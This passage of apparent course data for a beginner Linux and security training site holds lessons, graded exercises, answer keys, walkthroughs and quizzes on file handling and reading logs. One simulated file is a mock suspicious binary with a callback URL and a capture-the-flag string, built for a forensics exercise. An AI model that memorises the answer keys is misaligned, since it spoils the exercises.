<td>Links to programs in <code>/usr</code></td>
</tr>
<tr>
<td><code>/opt</code></td>
<td>Extra software</td>
</tr>
<tr>
<td><code>/srv</code></td>
<td>Data this server hands out</td>
</tr>
<tr>
<td><code>/tmp</code></td>
<td>Temporary files. Anyone can write here</td>
</tr>
<tr>
<td><code>/dev</code></td>
<td>Devices, shown as files</td>
</tr>
<tr>
<td><code>/proc</code>, <code>/sys</code></td>
<td>Live information from the kernel, shown as files</td>
</tr>
<tr>
<td><code>/boot</code></td>
<td>The kernel and boot loader</td>
</tr>
<tr>
<td><code>/mnt</code>, <code>/media</code></td>
<td>Places to attach other disks</td>
</tr>
</tbody></table></div>
<h2 id="s-paths">Paths</h2>
<p>An <strong>absolute</strong> path starts with <code>/</code> and works from anywhere: <code>/var/log/syslog</code>.
A <strong>relative</strong> path starts from where you are: <code>log/syslog</code>, if you are in <code>/var</code>.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Short form</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><code>.</code></td>
<td>This folder</td>
</tr>
<tr>
<td><code>..</code></td>
<td>The folder above</td>
</tr>
<tr>
<td><code>~</code></td>
<td>Your home</td>
</tr>
<tr>
<td><code>~priya</code></td>
<td>Priya&#39;s home</td>
</tr>
<tr>
<td><code>-</code></td>
<td>The previous folder, for <code>cd</code></td>
</tr>
</tbody></table></div>
<h2 id="s-commands">Commands</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>pwd</code></td>
<td>Where am I?</td>
</tr>
<tr>
<td><code>cd</code></td>
<td>Go somewhere. With nothing after it, go home</td>
</tr>
<tr>
<td><code>ls</code></td>
<td>List a folder</td>
</tr>
<tr>
<td><code>tree</code></td>
<td>Draw a folder and everything below it. <code>-L 2</code> limits the depth</td>
</tr>
<tr>
<td><code>pushd</code>, <code>popd</code>, <code>dirs</code></td>
<td>Remember folders on a stack, and go back</td>
</tr>
<tr>
<td><code>realpath</code></td>
<td>Turn any path into a full one</td>
</tr>
<tr>
<td><code>readlink</code></td>
<td>Show where a link points</td>
</tr>
<tr>
<td><code>basename</code>, <code>dirname</code></td>
<td>The last part of a path, or all but the last</td>
</tr>
</tbody></table></div>
<h2 id="s-reading-ls-l">Reading <code>ls -l</code></h2>
<p><code>-rw-r----- 1 syslog adm 86742 Nov 18 08:59 auth.log</code></p>
<p>Type and permissions, number of names, owner, group, size, date, name. The first letter is the type: <code>-</code> file, <code>d</code> folder, <code>l</code> link.</p>
<p>Useful options: <code>-a</code> hidden too, <code>-h</code> readable sizes, <code>-t</code> newest first, <code>-S</code> largest first, <code>-r</code> reverse, <code>-R</code> with subfolders, <code>-d</code> the folder itself.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://refspecs.linuxfoundation.org/FHS_3.0/fhs/index.html" target="_blank" rel="noopener noreferrer">Filesystem Hierarchy Standard</a></li>
<li><a href="https://attack.mitre.org/techniques/T1564/001/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK T1564.001: Hidden Files and Directories</a></li>
</ul>
`,module:"02-linux-101",rabbits:[{id:"drives",title:"Where are A and B?",story:"Linux has no drive letters: everything hangs under one slash. Windows starts at C because A and B were for floppy disks. The floppies are gone, and the gap is still there.",clue:"Try to go to the C drive.",when:"tried(/^cd [a-z]:/i)",link:["Drive letters","https://en.wikipedia.org/wiki/Drive_letter_assignment"],clueHtml:"Try to go to the C drive."},{id:"devnull",title:"The black hole",story:"You found /dev, where devices look like files. /dev/null swallows everything and gives nothing back. /dev/full always claims to be full, so programmers can test what happens then.",clue:"Visit the place where unwanted data goes.",when:"tried(/\\/dev\\/(null|zero|full|random|urandom)/)",link:["The null device","https://en.wikipedia.org/wiki/Null_device"],clueHtml:"Visit the place where unwanted data goes."}]},{schema_version:1,id:"03-files-and-folders",title:"Make, move and remove",summary:"Turn a messy inbox into a tidy case folder, and handle the file names that trip everyone up.",track:"core",difficulty:"beginner",estimated_minutes:25,tags:["linux","files","globbing","links"],objectives:["Create copy move and delete safely","Use wildcards and braces","Explain links and inodes"],standards:{mitre_attack:["T1070.004","T1036.008"]},lesson:"lesson.md",desktop:{machine:"linux",apps:["terminal","files","guide"],open:["terminal"],files:[{path:"/home/learner/inbox/door.log",content:`07:58 badge 1140 berth 4 opened
08:02 badge 1140 berth 4 closed
02:13 badge 0000 berth 4 opened
`},{path:"/home/learner/inbox/gate.log",content:`06:10 gate north open
18:40 gate north closed
`},{path:"/home/learner/inbox/crane.log",content:`crane 2 idle
crane 2 lift 14 t
`},{path:"/home/learner/inbox/photo.jpg",binary:!0,content:"ÿØÿà\0JFIF\0%NOISE4%"},{path:"/home/learner/inbox/meeting notes.txt",content:`Berth 4 door opened at 02:13 with badge 0000.
Nobody has badge 0000.
`},{path:"/home/learner/inbox/-old.txt",content:`delete me if you can
`},{path:"/home/learner/inbox/mystery",binary:!0,content:`PNG\r

\0\0\0\rIHDR\0\0\0\0à\b\0\0\0%NOISE3%`},{path:"/home/learner/inbox/tmp/a.tmp",content:`x
`},{path:"/home/learner/inbox/tmp/b.tmp",content:`x
`},{path:"/home/learner/inbox/empty",dir:!0}]},checks:[{id:"mk",title:"In your home, make a folder `case` with `logs`, `notes` and `evidence` inside",type:"simulated_state",condition:"isdir(/home/learner/case/logs) && isdir(/home/learner/case/notes) && isdir(/home/learner/case/evidence)",see:{t:"Commands",id:"s-commands"},near:[{k:"cmd",re:"^mkdir case$",fl:"",html:"One down. Now add the three folders inside it, for example with <code>mkdir case/{logs,notes,evidence}</code>."},{k:"cmd",re:"\\{[^}]*, ",fl:"",html:"No spaces inside the braces. The shell splits words at spaces."},{k:"cmd",re:"^mkdir (?!.*-p).*case\\/",fl:"",html:"If case does not exist yet, add <code>-p</code> so that it is made as well."}],hints:["Make sure you are in your home: type <code>cd</code>. Then think of one command that makes several folders.","With braces, <code>mkdir trip/{a,b}</code> means &quot;trip/a and trip/b&quot;. <code>-p</code> also makes <code>trip</code> if it is missing. No spaces inside the braces.","Type <code>mkdir -p case/{logs,notes,evidence}</code>, then <code>ls case</code> to check."],learnHtml:"<code>mkdir</code> makes folders. With <code>-p</code> it also makes the ones above if they are missing. Braces write out several names at once: <code>mkdir -p trip/{maps,photos}</code> makes both inside <code>trip</code>.",answer:{cmds:["cd","mkdir -p case/{logs,notes,evidence}"]},titleHtml:"In your home, make a folder <code>case</code> with <code>logs</code>, <code>notes</code> and <code>evidence</code> inside"},{id:"touch",title:"Create an empty file `case/notes/day1.txt`",type:"simulated_state",condition:"exists(/home/learner/case/notes/day1.txt)",see:{t:"Commands",id:"s-commands"},near:[{k:"cmd",re:"^touch day1",fl:"",html:"The file is in your home now. Give the path as well: <code>touch case/notes/day1.txt</code>."},{k:"cmd",re:"^mkdir .*day1",fl:"",html:"That makes a folder. For an empty file, use <code>touch</code>."}],hints:["The command that &quot;touches&quot; a file creates it if it does not exist.","Write the whole way to the new file: the folder, then the folder inside, then the name.","Type <code>touch case/notes/day1.txt</code>"],learnHtml:"<code>touch</code> creates an empty file, or updates the date of one that exists. Give it the path where the file should be.",answer:{cmds:["touch case/notes/day1.txt"]},titleHtml:"Create an empty file <code>case/notes/day1.txt</code>"},{id:"cp",title:"Copy all three log files from `inbox` to `case/logs` in one command",type:"simulated_state",condition:"typed(/^cp .*\\*/) && exists(/home/learner/case/logs/door.log) && exists(/home/learner/case/logs/gate.log) && exists(/home/learner/case/logs/crane.log) && exists(/home/learner/inbox/door.log)",see:{t:"Many names at once",id:"s-many-names-at-once"},near:[{k:"cmd",re:"^mv ",fl:"",html:"That moves the files, and the originals are gone. Move them back, then use <code>cp</code>."},{k:"cmd",re:"^cp \\*\\.log",fl:"",html:"You are not in the inbox folder. Put the folder in front: <code>inbox/*.log</code>."},{k:"prog",name:"cp"}],hints:["All three names end in the same four characters.","<code>*.log</code> stands for all of them. The files are in inbox, so put <code>inbox/</code> in front. The target comes last.","Type <code>cp inbox/*.log case/logs/</code>. The shell turns the star into the three names before <code>cp</code> starts."],learnHtml:"<code>cp</code> copies. First what, then where. A <strong>wildcard</strong> saves typing: <code>*.txt</code> stands for every name that ends in .txt. Try <code>echo inbox/*.log</code> first to see what it will match.",answer:{cmds:["cp inbox/*.log case/logs/"]},titleHtml:"Copy all three log files from <code>inbox</code> to <code>case/logs</code> in one command"},{id:"mv",title:"Move `photo.jpg` to `case/evidence` and name it `door.jpg`",type:"simulated_state",condition:"exists(/home/learner/case/evidence/door.jpg) && gone(/home/learner/inbox/photo.jpg)",see:{t:"Commands",id:"s-commands"},near:[{k:"cmd",re:"^mv \\S*photo\\.jpg \\S*evidence\\/?$",fl:"",html:"It moved, but it kept its old name. Rename it: <code>mv case/evidence/photo.jpg case/evidence/door.jpg</code>."},{k:"cmd",re:"^cp .*photo",fl:"",html:"That made a copy, so the original is still in inbox. Use <code>mv</code>, or remove the original."}],hints:["Moving and renaming is one command.","First the file as it is now, then the place and the new name.","Type <code>mv inbox/photo.jpg case/evidence/door.jpg</code>"],learnHtml:"<code>mv</code> moves a file. If the target ends in a new name, it is renamed on the way. Moving and renaming are the same thing to Linux.",answer:{cmds:["mv inbox/photo.jpg case/evidence/door.jpg"]},titleHtml:"Move <code>photo.jpg</code> to <code>case/evidence</code> and name it <code>door.jpg</code>"},{id:"sp",title:"Copy the file with a space in its name to `case/notes`",type:"simulated_state",condition:"exists(/home/learner/case/notes/meeting notes.txt)",see:{t:"Awkward names",id:"s-awkward-names"},near:[{k:"cmd",re:`^cp [^"'\\\\]*meeting notes`,fl:"",html:"The shell saw two names there. Put quotes around the whole path."}],hints:["Type <code>ls inbox</code> first and look at the name. How would the shell know that it is one name and not two?","Quotes keep it together. Put them around the whole path, and leave the target outside.","Type <code>cp &quot;inbox/meeting notes.txt&quot; case/notes/</code>"],learnHtml:"The shell splits a line at every space, so <code>my file.txt</code> looks like two names. Quotes keep it together: <code>&quot;my file.txt&quot;</code>. The Tab key also does this for you.",answer:{cmds:['cp "inbox/meeting notes.txt" case/notes/']},titleHtml:"Copy the file with a space in its name to <code>case/notes</code>"},{id:"what",title:"`inbox/mystery` has no ending. What kind of picture is it?",detail:"Ask `file`.",type:"answer_submitted",prompt:"Format",accept:["PNG","PNG image",".png","PNG image data"],see:{t:"Commands",id:"s-commands"},near:[{k:"ans",v:"jpg",html:"Not quite. Run <code>file inbox/mystery</code> and read the first word after the name."},{k:"ans",v:"jpeg",html:"Not quite. Run <code>file inbox/mystery</code> and read the first word after the name."}],hints:["There is a command that looks inside and tells you the type. Its name is very simple.","It is called <code>file</code>. Give it the path to the mystery.","<code>file inbox/mystery</code> says &quot;PNG image data&quot;, so it is a <strong>PNG</strong>."],learnHtml:"The ending of a name proves nothing. <code>file</code> looks at the first bytes and tells you what is really inside.",answer:{v:"PNG"},titleHtml:"<code>inbox/mystery</code> has no ending. What kind of picture is it?",detailHtml:"Ask <code>file</code>."},{id:"rmd",title:"Remove the empty folder with `rmdir`, and `inbox/tmp` with everything in it",type:"simulated_state",condition:"typed(/^rmdir /) && gone(/home/learner/inbox/empty) && gone(/home/learner/inbox/tmp)",see:{t:"Commands",id:"s-commands"},near:[{k:"cmd",re:"^rmdir .*tmp",fl:"",html:"That folder is not empty, so <code>rmdir</code> refuses. Use <code>rm -r</code> for it."},{k:"cmd",re:"^rm (?!.*-\\w*r).*(tmp|empty)",fl:"",html:"<code>rm</code> alone does not remove folders. Use <code>rmdir</code> for the empty one and <code>rm -r</code> for the other."},{k:"cmd",re:"^rm -\\w*r.*empty",fl:"",html:"It is gone, but this time use <code>rmdir</code> for an empty folder. Make a new one with <code>mkdir inbox/empty</code> and try."}],hints:["Two folders, two different commands. One is empty and one is not.","<code>rmdir</code> refuses if there is something inside, which protects you. For the other folder you need <code>rm</code> with an option that means &quot;and everything in it&quot;.","Type <code>rmdir inbox/empty</code>, then <code>rm -r inbox/tmp</code>"],learnHtml:"<code>rmdir</code> only removes empty folders, which makes it safe. <code>rm -r</code> removes a folder and everything in it, with no undo. Look with <code>ls</code> before you use it.",answer:{cmds:["rmdir inbox/empty","rm -r inbox/tmp"]},titleHtml:"Remove the empty folder with <code>rmdir</code>, and <code>inbox/tmp</code> with everything in it"},{id:"dash",title:"Delete the file called `-old.txt`",type:"simulated_state",condition:"gone(/home/learner/inbox/-old.txt)",see:{t:"Awkward names",id:"s-awkward-names"},near:[{k:"cmd",re:`^rm ["']?-old`,fl:"",html:"<code>rm</code> thinks -old.txt is an option. Quotes do not help, because the shell removes them. Put a path in front of the name."}],hints:["<code>rm</code> sees the dash first and thinks an option is coming. How can you make sure that the dash is not at the beginning?","Write a path in front of the name, such as <code>./name</code> or <code>folder/name</code>.","From your home, type <code>rm inbox/-old.txt</code>. Inside inbox, <code>rm ./-old.txt</code> works too."],learnHtml:"Options start with a dash, so <code>rm</code> takes this name for an option. Give it a path in front of the name, or write <code>--</code> first, which means &quot;no more options&quot;.",answer:{cmds:["rm inbox/-old.txt"]},titleHtml:"Delete the file called <code>-old.txt</code>"},{id:"ln",title:"Make a link called `today` in your home that points to `case/notes/day1.txt`",type:"simulated_state",condition:"islink(/home/learner/today)",see:{t:"Links and inodes",id:"s-links-and-inodes"},near:[{k:"cmd",re:"^ln (?!.*-s).*today",fl:"",html:"That made a hard link. Remove it, and add <code>-s</code> for a signpost."},{k:"cmd",re:"^ln -s (~\\/)?today",fl:"",html:"The order is the other way round: first the target, then the new name."}],hints:["You need <code>ln</code> with the option for a symbolic link.","The order is: <code>ln -s</code>, then where it should point, then the name of the link.","Go home with <code>cd</code>, then type <code>ln -s case/notes/day1.txt today</code>. <code>ls -l</code> shows it with an arrow."],learnHtml:"A <strong>symbolic link</strong> is a signpost that points to another file. Write the target first, then the name of the link: <code>ln -s /var/log logs</code>.",answer:{cmds:["cd","ln -s case/notes/day1.txt today"]},titleHtml:"Make a link called <code>today</code> in your home that points to <code>case/notes/day1.txt</code>"},{id:"hard",title:"Give `case/logs/door.log` a second name, `case/evidence/door.log`, with a hard link",detail:"Then compare them with `ls -li`. Same inode, same file.",type:"simulated_state",condition:"typed(/^ln (?!.*-s)/) && exists(/home/learner/case/evidence/door.log)",see:{t:"Links and inodes",id:"s-links-and-inodes"},near:[{k:"cmd",re:"^cp .*door\\.log",fl:"",html:"That is a copy, with its own data. Remove it and use <code>ln</code> instead."},{k:"cmd",re:"^ln -s .*door",fl:"",html:"That is a signpost. Remove it, and leave out <code>-s</code>."}],hints:["It is the same command as before, without one option.","First the file that exists, then the second name for it.","Type <code>ln case/logs/door.log case/evidence/door.log</code>. Now <code>ls -li case/logs case/evidence</code> shows the same first number for both."],learnHtml:"A <strong>hard link</strong> is a second name for the same data. Both names are equal, and the data stays until the last name is gone. It is the same command, without <code>-s</code>.",answer:{cmds:["ln case/logs/door.log case/evidence/door.log"]},titleHtml:"Give <code>case/logs/door.log</code> a second name, <code>case/evidence/door.log</code>, with a hard link",detailHtml:"Then compare them with <code>ls -li</code>. Same inode, same file."},{id:"bak",title:"Copy the whole `case` folder to `case-backup`",type:"simulated_state",condition:"exists(/home/learner/case-backup/logs/door.log)",see:{t:"Commands",id:"s-commands"},near:[{k:"cmd",re:"^cp case ",fl:"",html:"<code>cp</code> left out the folder. Add <code>-r</code>."},{k:"prog",name:"cp"}],hints:["<code>cp</code> can copy folders too, if you tell it to go inside.","The option is <code>-r</code>, for recursive.","Type <code>cp -r case case-backup</code>"],learnHtml:"<code>cp</code> skips folders unless you say <code>-r</code>, for <strong>recursive</strong>: the folder and everything below it. Make a copy like this before you change something important.",answer:{cmds:["cp -r case case-backup"]},titleHtml:"Copy the whole <code>case</code> folder to <code>case-backup</code>"}],flags:[],quiz:[{id:"q1",prompt:"What does `rm` do with the files it removes?",options:["Removes them. There is no undo","Archives them","Asks you to confirm each one","Moves them to a recycle bin"],correct:0,explanation:"Use `rm -i` to be asked, and list with `ls` first when you use a wildcard.",promptHtml:"What does <code>rm</code> do with the files it removes?",optionsHtml:["Removes them. There is no undo","Archives them","Asks you to confirm each one","Moves them to a recycle bin"],explHtml:"Use <code>rm -i</code> to be asked, and list with <code>ls</code> first when you use a wildcard."},{id:"q2",prompt:"You delete a file that has a second hard link. What happens to the data?",options:["It moves to /tmp","It stays until the last name is removed","It is gone","The link breaks"],correct:1,explanation:"Both names point to the same inode. A symbolic link would break.",promptHtml:"You delete a file that has a second hard link. What happens to the data?",optionsHtml:["It moves to /tmp","It stays until the last name is removed","It is gone","The link breaks"],explHtml:"Both names point to the same inode. A symbolic link would break."},{id:"q3",prompt:"What does `ls file[1-3].txt` match?",options:["file1.txt, file2.txt and file3.txt","Only file1-3.txt","Nothing","All files"],correct:0,explanation:"Square brackets match one character from a range.",promptHtml:"What does <code>ls file[1-3].txt</code> match?",optionsHtml:["file1.txt, file2.txt and file3.txt","Only file1-3.txt","Nothing","All files"],explHtml:"Square brackets match one character from a range."},{id:"q4",prompt:"Who expands the `*` in `cp *.log backup/`?",options:["The kernel","The disk","cp","The shell before cp starts"],correct:3,explanation:"The command only sees the finished list of names. That is why wildcards work with every command.",promptHtml:"Who expands the <code>*</code> in <code>cp *.log backup/</code>?",optionsHtml:["The kernel","The disk","cp","The shell before cp starts"],explHtml:"The command only sees the finished list of names. That is why wildcards work with every command."}],groups:[{title:"Build a case folder",checks:["mk","touch","cp","mv"]},{title:"Tricky names",checks:["sp","what","rmd","dash"]},{title:"Two names, one file",checks:["ln","hard","bak"]}],walk:`<ol>
<li><code>mkdir -p case/{logs,notes,evidence}</code></li>
<li><code>touch case/notes/day1.txt</code></li>
<li><code>cp inbox/*.log case/logs/</code></li>
<li><code>mv inbox/photo.jpg case/evidence/door.jpg</code></li>
<li><code>cp &quot;inbox/meeting notes.txt&quot; case/notes/</code></li>
<li><code>file inbox/mystery</code>: PNG image data.</li>
<li><code>rmdir inbox/empty</code>, then <code>rm -r inbox/tmp</code></li>
<li><code>rm inbox/-old.txt</code></li>
<li><code>ln -s case/notes/day1.txt today</code></li>
<li><code>ln case/logs/door.log case/evidence/door.log</code></li>
<li><code>cp -r case case-backup</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>The seven commands you will use every day</li>
<li>How to name many files at once</li>
<li>What a file name really is</li>
</ul>
<h2 id="s-commands">Commands</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>touch a.txt</code></td>
<td>Creates an empty file, or updates its date</td>
</tr>
<tr>
<td><code>mkdir -p a/b/c</code></td>
<td>Makes folders, and the ones above if needed</td>
</tr>
<tr>
<td><code>cp a b</code></td>
<td>Copies. <code>-r</code> for folders, <code>-i</code> to ask first, <code>-p</code> to keep dates and rights</td>
</tr>
<tr>
<td><code>mv a b</code></td>
<td>Moves or renames. It is the same thing</td>
</tr>
<tr>
<td><code>rm a</code></td>
<td>Removes. <code>-r</code> for folders, <code>-i</code> to ask first</td>
</tr>
<tr>
<td><code>rmdir a</code></td>
<td>Removes a folder, only if it is empty</td>
</tr>
<tr>
<td><code>ln -s target name</code></td>
<td>Makes a symbolic link</td>
</tr>
<tr>
<td><code>stat a</code></td>
<td>Everything the file system knows about a file</td>
</tr>
<tr>
<td><code>file a</code></td>
<td>Works out what is inside, whatever the name says</td>
</tr>
<tr>
<td><code>mktemp</code></td>
<td>Makes a temporary file with a name nobody can guess</td>
</tr>
<tr>
<td><code>shred -u a</code></td>
<td>Overwrites, then removes. Not reliable on SSDs</td>
</tr>
</tbody></table></div>
<h2 id="s-many-names-at-once">Many names at once</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Pattern</th>
<th>Matches</th>
</tr>
</thead>
<tbody><tr>
<td><code>*</code></td>
<td>Anything, also nothing</td>
</tr>
<tr>
<td><code>?</code></td>
<td>Exactly one character</td>
</tr>
<tr>
<td><code>[abc]</code>, <code>[0-9]</code></td>
<td>One character from the set</td>
</tr>
<tr>
<td><code>{a,b,c}</code></td>
<td>Not a match: it writes out every version</td>
</tr>
</tbody></table></div>
<p>The <strong>shell</strong> replaces the pattern before the command runs. Try <code>echo *.log</code> to see what a command would get. Do that before every <code>rm</code> with a <code>*</code>.</p>
<h2 id="s-awkward-names">Awkward names</h2>
<ul>
<li><strong>Spaces:</strong> <code>&quot;meeting notes.txt&quot;</code> or <code>meeting\\ notes.txt</code>.</li>
<li><strong>Leading dash:</strong> <code>./-old.txt</code>, or <code>rm -- -old.txt</code>. Two dashes mean &quot;no more options&quot;.</li>
<li>Linux cares about capitals. <code>Notes.txt</code> and <code>notes.txt</code> are two files.</li>
</ul>
<h2 id="s-links-and-inodes">Links and inodes</h2>
<p>A file&#39;s data and details live in an <strong>inode</strong>. A name in a folder only points to it.</p>
<ul>
<li>A <strong>hard link</strong> is a second name for the same inode. Remove one, the other still works.</li>
<li>A <strong>symbolic link</strong> is a small file that holds a path. Remove the target and it breaks.</li>
</ul>
<p><code>ls -li</code> shows the inode number. The number after the permissions counts the names.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.gnu.org/software/coreutils/manual/coreutils.html" target="_blank" rel="noopener noreferrer">GNU Coreutils manual</a></li>
</ul>
`,module:"02-linux-101",rabbits:[{id:"toystory",title:"They deleted Toy Story 2",story:"In 1998, someone at Pixar ran an rm command in the wrong place, and about 90% of the film was gone. The backups did not work either. It was saved by a copy on the home computer of Galyn Susman, who was working from home with a new baby.",clue:"Delete with a star, and hope you are in the right folder.",when:"tried(/^(sudo )?rm\\b.*\\*/)",link:["The full story","https://www.techdirt.com/2012/05/18/how-toy-story-2-almost-got-deleted-except-that-one-person-made-home-backup"],clueHtml:"Delete with a star, and hope you are in the right folder."},{id:"grass",title:"Go outside",story:"You touched grass. The file is empty, but the feeling is real. Now try the other kind: ten minutes away from the screen helps you learn, too.",clue:"People online tell you to do this. `touch` can help.",when:"tried(/^touch .*grass/i)",link:["Where the phrase comes from","https://knowyourmeme.com/memes/touch-grass"],clueHtml:"People online tell you to do this. <code>touch</code> can help."}]},{schema_version:1,id:"04-reading-files",title:"Read anything",summary:"Peek at huge logs without drowning in them, compare two versions, and read what is hidden in a program.",track:"core",difficulty:"beginner",estimated_minutes:25,tags:["linux","logs","less","diff","strings"],objectives:["Pick the right command for the size of the file","Search inside a pager","Compare files and look inside binary ones"],standards:{mitre_attack:["T1005","T1027"],nist:["SP 800-92"]},lesson:"lesson.md",desktop:{machine:"linux",apps:["terminal","files","editor","guide"],open:["terminal"],files:[{path:"/home/learner/configs/sshd-monday.conf",content:`Port 22
LoginGraceTime 2m
PermitRootLogin no
MaxAuthTries 6
PubkeyAuthentication yes
PasswordAuthentication yes
X11Forwarding no
PrintMotd no
`,age:2},{path:"/home/learner/configs/sshd-tuesday.conf",content:`Port 22
LoginGraceTime 2m
PermitRootLogin yes
MaxAuthTries 6
PubkeyAuthentication yes
PasswordAuthentication yes
X11Forwarding no
PrintMotd no
`,age:1},{path:"/home/learner/configs/updater",binary:!0,mode:"755",content:"ELF\0\0\0\0\0\0\0\0\0\0>\0%NOISE5%\0/lib64/ld-linux-x86-64.so.2\0libc.so.6\0puts\0connect\0\0Checking for updates...\0http://203.0.113.50/check\0SHELLSCHOOL{strings_tell_tales}\0%NOISE6%"}]},checks:[{id:"cat",title:"Print `notes.txt` with line numbers",detail:"Look for an option of `cat`, or use `nl`.",type:"simulated_state",condition:"typed(/^(cat -\\w*n\\w* |nl )/) && read(/home/learner/notes.txt)",see:{t:"Pick by size",id:"s-pick-by-size"},near:[{k:"cmd",re:"^cat notes\\.txt$",fl:"",html:"That prints it. Now add the option for line numbers: <code>-n</code>."}],hints:["<code>cat</code> prints the file. Which option adds numbers?","<code>man cat</code> lists it. The option is the first letter of &quot;number&quot;.","Type <code>cat -n notes.txt</code>"],learnHtml:"<code>cat</code> prints a whole file at once, which is fine when it is short. Numbered lines help when you want to tell somebody where to look.",answer:{cmds:["cat -n notes.txt"]},titleHtml:"Print <code>notes.txt</code> with line numbers",detailHtml:"Look for an option of <code>cat</code>, or use <code>nl</code>."},{id:"head",title:"Show only the first 5 lines of `/var/log/auth.log`",type:"simulated_state",condition:"typed(/^head (-n ?5|-5) .*auth\\.log/)",see:{t:"Pick by size",id:"s-pick-by-size"},near:[{k:"cmd",re:"^head \\/var\\/log\\/auth\\.log$",fl:"",html:"That shows ten lines, which is the default. Add <code>-n 5</code>."},{k:"prog",name:"head"}],hints:["The command for the beginning of a file is named after a part of the body.","<code>head</code> shows 10 lines unless you say how many with <code>-n</code>.","Type <code>head -n 5 /var/log/auth.log</code>"],learnHtml:"Logs can be millions of lines long. <code>head</code> shows only the beginning, and <code>-n</code> sets how many lines. For example, <code>head -n 20 file</code>.",answer:{cmds:["head -n 5 /var/log/auth.log"]},titleHtml:"Show only the first 5 lines of <code>/var/log/auth.log</code>"},{id:"tail",title:"Show only the last 3 lines of `/var/log/auth.log`",type:"simulated_state",condition:"typed(/^tail (-n ?3|-3) .*auth\\.log/)",see:{t:"Pick by size",id:"s-pick-by-size"},near:[{k:"cmd",re:"^tail \\/var\\/log\\/auth\\.log$",fl:"",html:"That shows ten lines. Add <code>-n 3</code>."},{k:"prog",name:"tail"}],hints:["It is the opposite of head.","The option is the same: <code>-n</code> and the number of lines.","Type <code>tail -n 3 /var/log/auth.log</code>. These are the three newest entries."],learnHtml:"New lines are added at the end of a log, so the end is usually what matters. <code>tail</code> works just like <code>head</code>.",answer:{cmds:["tail -n 3 /var/log/auth.log"]},titleHtml:"Show only the last 3 lines of <code>/var/log/auth.log</code>"},{id:"wc",title:"How many lines does `/var/log/syslog` have?",type:"answer_submitted",prompt:"Lines",accept:["340"],see:{t:"Pick by size",id:"s-pick-by-size"},near:[{k:"cmd",re:"^wc \\/var\\/log\\/syslog$",fl:"",html:"The first number is the lines, then words, then bytes."}],hints:["&quot;wc&quot; stands for word count, but it counts lines as well.","With <code>-l</code> it prints only the number of lines.","<code>wc -l /var/log/syslog</code> prints <strong>340</strong>."],learnHtml:"<code>wc</code> stands for word count. It prints lines, words and bytes, in that order. With <code>-l</code> you get only the lines.",answer:{v:"340"},titleHtml:"How many lines does <code>/var/log/syslog</code> have?"},{id:"less",title:"Open `/var/log/syslog` in `less`. Search for ERROR, jump to the end, then leave",detail:"`/ERROR` and Enter, `G` for the end, `q` to leave.",type:"simulated_state",condition:"pager-search && pager-end && pager-quit",see:{t:"Inside less and man",id:"s-inside-less-and-man"},near:[{k:"if",cond:"pager-search && !pager-end",html:"You found it. Now press a capital <code>G</code> to jump to the end, then <code>q</code>."},{k:"if",cond:"pager-end && !pager-search",html:"You are at the end. Now search: type <code>/ERROR</code> and press Enter."},{k:"if",cond:"pager-quit && !pager-search",html:"You left without searching. Open it again and type <code>/ERROR</code> and Enter."}],hints:["Open it first: <code>less /var/log/syslog</code>. Everything else happens inside.","To search, type a slash, then the word, then Enter. A capital G goes to the end, a small g back to the start.","<code>/ERROR</code> and Enter, then Shift+G, then <code>q</code>."],learnHtml:"<code>less</code> opens a file without loading all of it, so even a huge log opens at once. The manual pages use it too, so you already know some of the keys.",answer:{steps:["<code>/ERROR</code> and Enter, then Shift+G, then <code>q</code>."]},titleHtml:"Open <code>/var/log/syslog</code> in <code>less</code>. Search for ERROR, jump to the end, then leave",detailHtml:"<code>/ERROR</code> and Enter, <code>G</code> for the end, <code>q</code> to leave."},{id:"follow",title:"Follow the log live with `tail -f`, then stop",type:"simulated_state",condition:"tried(/^tail .*-\\w*f/) && ctrlc",see:{t:"Pick by size",id:"s-pick-by-size"},near:[],hints:["<code>tail</code> has an option that keeps following the file.","It is <code>-f</code>. The command does not end by itself, so you have to stop it.","Type <code>tail -f /var/log/syslog</code>. After a moment, press Ctrl+C."],learnHtml:"<code>tail -f</code> keeps running and shows new lines as they arrive. It is perfect for watching a log while you test something. It never ends by itself, so stop it with Ctrl+C.",answer:{steps:["Type <code>tail -f /var/log/syslog</code>.","After a moment, press Ctrl+C."]},titleHtml:"Follow the log live with <code>tail -f</code>, then stop"},{id:"diff",title:"The ssh settings changed between Monday and Tuesday. Which setting?",detail:"Compare the two files in `configs`.",type:"answer_submitted",prompt:"Setting",accept:["PermitRootLogin","PermitRootLogin yes"],wrong:"Lines that start with < come from the first file, and > from the second.",see:{t:"Comparing",id:"s-comparing"},near:[{k:"cmd",re:"^diff \\S+$",fl:"",html:"<code>diff</code> needs two files."},{k:"cmd",re:"^cat configs",fl:"",html:"You could compare them by eye. Now imagine 500 lines, and use <code>diff</code> with both names."},{k:"ans",v:"yes",html:"That is the new value. Which setting is it?"}],hints:["Look at what is in the folder first: <code>ls configs</code>.","<code>diff</code> needs both files, the older one first. It prints only what is different.","<code>diff configs/sshd-monday.conf configs/sshd-tuesday.conf</code> shows that <strong>PermitRootLogin</strong> went from no to yes. Now anyone can try to log in as root."],learnHtml:"<code>diff</code> prints only the lines that are different. A line with <code>&lt;</code> comes from the first file, and one with <code>&gt;</code> from the second.",answer:{v:"PermitRootLogin"},titleHtml:"The ssh settings changed between Monday and Tuesday. Which setting?",detailHtml:"Compare the two files in <code>configs</code>."},{id:"hexd",title:"Look at the first bytes of `configs/updater` in hex",detail:"`xxd` or `hexdump -C`. Pipe it into `head` so it stops early.",type:"simulated_state",condition:"typed(/^(xxd|hexdump) .*updater/)",see:{t:"Binary files",id:"s-binary-files"},near:[{k:"cmd",re:"^cat .*updater",fl:"",html:"That is a program, not text. If your screen looks strange, type <code>clear</code>. Then use <code>xxd configs/updater | head</code>."}],hints:["You want to see bytes, not text. Which command did the lesson name for that?","<code>xxd</code> prints them in hex. The file is long, so send the result to <code>head</code>.","Type <code>xxd configs/updater | head</code>. The first bytes 